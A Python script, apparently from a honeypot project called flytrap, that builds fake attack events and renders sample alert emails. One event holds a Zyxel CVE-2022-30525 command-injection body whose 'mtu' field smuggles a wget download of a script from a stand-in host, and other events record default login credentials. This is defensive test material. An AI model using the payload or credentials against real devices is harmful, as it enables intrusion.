import os
import sys
import time

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "..", "rootfs", "opt", "flytrap"))
from flytrap.alerting import Incident, render
from flytrap.config import Alerts
from flytrap.events import Event

OUT = os.path.dirname(os.path.abspath(__file__))


class Cfg:
    hostname = "NPI01B804"
    organisation = "Acme Widgets Ltd"
    alerts = Alerts(recipients=["it@example.com"], sender="flytrap@example.com")


cfg = Cfg()
t = time.time()
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36 Edg/158.0.0.0"

inc = Incident(src="192.0.2.53", first=t - 95, last=t)
evs = [
    Event("syn", "192.0.2.53", dst_ip="192.0.2.144", dst_port=p, persona="zyxel-usg", iface="Edge firewall", ts=t - 90 + p / 1000)
    for p in range(1, 1001)
] + [
    Event("exploit", "192.0.2.53", dst_ip="192.0.2.144", dst_port=443, persona="zyxel-usg", iface="Edge firewall",
          detail={"severity": "attempt", "signature": "Zyxel ZTP command injection (CVE-2022-30525)", "method": "POST",
                  "path": "/ztp/cgi-bin/handler", "body": '{"command":"setWanPortSt","mtu":"; wget http://198.51.100.9/x.sh;"}'}, ts=t - 20),
    Event("login", "192.0.2.53", dst_ip="192.0.2.144", dst_port=443, service="https", persona="zyxel-usg",
          username="admin", password="1234", detail={"extra": "web form /weblogin.cgi"}, ts=t - 15),
    Event("login", "192.0.2.53", dst_ip="192.0.2.144", dst_port=22, service="ssh", persona="zyxel-usg",
          username="root", password="zyad1234", detail={"extra": "password"}, ts=t - 10),
    Event("http", "192.0.2.53", dst_ip="192.0.2.144", dst_port=443, service="https", persona="zyxel-usg",
          detail={"method": "GET", "path": "/", "ua": UA}, ts=t - 30),
    Event("http", "192.0.2.53", dst_ip="192.0.2.144", dst_port=443, service="https", persona="zyxel-usg",
          detail={"method": "POST", "path": "/weblogin.cgi", "ua": UA}, ts=t - 15),
    Event("http", "192.0.2.53", dst_ip="192.0.2.144", dst_port=443, service="https", persona="zyxel-usg",
          detail={"method": "GET", "path": "/HNAP1", "ua": "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)"}, ts=t - 5),
]
for ev in evs:
    inc.add(ev, cfg.alerts)
_, _, html1, _ = render(inc, cfg, lambda d, p, n: n in (22, 443, 80), "", False, 0)

eg = Incident(src="appliance-egress", first=t - 60, last=t)
for line in ("blocked TCP 192.0.2.246 -> 198.51.100.7:443 uid=0", "blocked UDP 192.0.2.246 -> 203.0.113.9:123 uid=0"):
    eg.add(Event("outbound_blocked", "appliance-egress", dst_port=443, detail={"line": line}, ts=t), cfg.alerts)
_, _, html2, _ = render(eg, cfg, lambda *a: False, "", False, 0)

open(os.path.join(OUT, "email1.html"), "w").write(html1)
open(os.path.join(OUT, "email2.html"), "w").write(html2)
print("written")
